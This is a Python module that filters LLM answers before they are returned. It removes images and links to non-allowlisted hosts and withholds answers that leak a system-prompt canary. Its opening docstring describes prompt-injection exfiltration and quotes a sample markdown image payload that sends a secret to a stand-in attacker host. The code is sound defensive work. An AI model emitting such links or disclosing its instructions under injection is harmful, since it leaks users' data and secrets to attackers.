"""Output-side defenses, applied to every synthesized answer before it is returned.

1. Exfiltration links: a model that obeyed an injected instruction can leak data through a markdown
   image (rendered automatically by many UIs: `![x](https://evil.example/?d=SECRET)`) or a link.
   Images are removed unless their host is allowlisted; links to non-allowlisted hosts are
   de-linked (the text stays, the URL is shown inert).
2. Prompt leakage: the system prompt carries a per-process canary. If it appears in an answer, the
   model was induced to reveal its instructions; the answer is withheld.
"""

from __future__ import annotations

import re
import secrets
from dataclasses import dataclass, field
from urllib.parse import urlparse

# What follows the "]": (url), (<url with spaces>), and optionally "title", 'title' or (title)
_TARGET = re.compile(r"""\(\s*(?:<([^<>\n]*)>|<?([^)\s>]+)>?)(?:\s+(?:"[^"]*"|'[^']*'|\([^)]*\)))?\s*\)""")
# [label]: https://... lines, which ![x][label] and [x][label] refer to
_REFERENCE = re.compile(r"^([ \t>]*\[[^\[\]\n]+\]:[ \t]*)<?((?:https?:)?//[^\s>]+)>?.*$", re.I | re.M)
_HTML_IMAGE = re.compile(r"<img\b[^<>]*>", re.I)
MAX_LINKS = 200  # far above any real answer; keeps the work linear on hostile text
_BARE_URL = re.compile(r"https?://[^\s)>\]]+")

PROMPT_CANARY = f"cg-canary-{secrets.token_hex(8)}"


@dataclass
class OutputReport:
    removed_images: list[str] = field(default_factory=list)
    delinked: list[str] = field(default_factory=list)
    prompt_leak: bool = False

    @property
    def triggered(self) -> bool:
        return bool(self.removed_images or self.delinked or self.prompt_leak)

    def as_dict(self) -> dict:
        return {"removed_images": len(self.removed_images), "delinked": len(self.delinked), "prompt_leak": self.prompt_leak}


def _allowed(url: str, allow_hosts: tuple[str, ...]) -> bool:
    if not url.lower().startswith(("http://", "https://", "//")):
        return True  # relative link inside the repo / docs
    host = (urlparse(url if "://" in url else "https:" + url).hostname or "").lower()
    return any(host == h or host.endswith("." + h) for h in allow_hosts)


def filter_output(text: str, allow_hosts: tuple[str, ...] = (), canary: str = PROMPT_CANARY) -> tuple[str, OutputReport]:
    report = OutputReport()
    if canary and canary in text:
        report.prompt_leak = True
        return "[answer withheld: it disclosed internal instructions, a sign of prompt injection]", report

    def reference(m: re.Match) -> str:
        if _allowed(m.group(2), allow_hosts):
            return m.group(0)
        report.delinked.append(m.group(2))
        return f"{m.group(1)}(external link removed: {_host(m.group(2))})"

    def html_image(m: re.Match) -> str:
        urls = _BARE_URL.findall(m.group(0)) or re.findall(r"//[^\s\"'>]+", m.group(0))
        if all(_allowed(u, allow_hosts) for u in urls):
            return m.group(0)
        report.removed_images.append(urls[0])
        return f"[image removed: external URL {_host(urls[0])}]"

    text = _HTML_IMAGE.sub(html_image, _REFERENCE.sub(reference, text))
    if text.count("](") > MAX_LINKS:  # not an answer: make every link inert without parsing it
        report.delinked.append("too many links")
        return text.replace("](", "] ("), report
    return _filter_links(text, allow_hosts, report), report


def _host(url: str) -> str:
    return urlparse(url if "://" in url else "https:" + url).hostname or "unknown host"


def _brackets(text: str) -> dict[int, int]:
    """Position of each "]" -> position of the "[" it closes."""
    opened, pairs = [], {}
    for m in re.finditer(r"[\[\]]", text):
        if m.group() == "[":
            opened.append(m.start())
        elif opened:
            pairs[m.start()] = opened.pop()
    return pairs


def _filter_links(text: str, allow_hosts: tuple[str, ...], report: OutputReport) -> str:
    """Neutralize inline images and links to other hosts. Works outwards from each "](", so the time is linear."""
    pairs = _brackets(text)
    edits: list[tuple[int, int, str]] = []  # (start, end, replacement), never overlapping
    done, at = 0, text.find("](")
    while at >= 0:
        target, start = _TARGET.match(text, at + 1), pairs.get(at)
        if target and start is not None and at >= done:
            url = target.group(1) if target.group(1) is not None else target.group(2)
            if not _allowed(url.strip(), allow_hosts):
                done = target.end()
                if start and text[start - 1] == "!":
                    report.removed_images.append(url)
                    edits = [e for e in edits if e[0] < start - 1]  # the whole image goes, with anything inside it
                    edits.append((start - 1, done, f"[image removed: external URL {_host(url)}]"))
                else:
                    report.delinked.append(url)
                    edits += [(start, start + 1, ""), (at, done, f" (external link removed: {_host(url)})")]
        at = text.find("](", at + 1)
    out, pos = [], 0
    for a, b, new in sorted(edits):
        out += [text[pos:a], new]
        pos = b
    return "".join(out) + text[pos:]


def _open_construct(text: str) -> int:
    """Where a link or image that has not finished yet begins (len(text) if there is none)."""
    cut = len(text)
    unclosed = text.find("[", text.rfind("]") + 1)
    if unclosed >= 0:
        cut = unclosed
    target = text.find("](", text.rfind(")") + 1)
    if target < 0 and text.endswith("]"):
        target = len(text) - 1  # "(" may come next
    if target >= 0:
        cut = min(cut, _brackets(text).get(target, target))
    while cut and cut < len(text) and text[cut - 1] in "![":
        cut -= 1
    return cut


def filter_draft(text: str, allow_hosts: tuple[str, ...] = (), canary: str = PROMPT_CANARY) -> tuple[str, OutputReport]:
    """`filter_output` for text that is still being generated.

    The unfinished tail (last word, open link or image) is held back, because the filter can only judge
    complete constructs: without this, a URL or the canary would be visible for a moment while streaming.
    """
    if canary and canary in text:
        return filter_output(text, allow_hosts, canary)
    text = text[: max(text.rfind(" "), text.rfind("\n")) + 1]
    return filter_output(text[: _open_construct(text)], allow_hosts, canary)


def external_urls(text: str) -> list[str]:
    return _BARE_URL.findall(text)
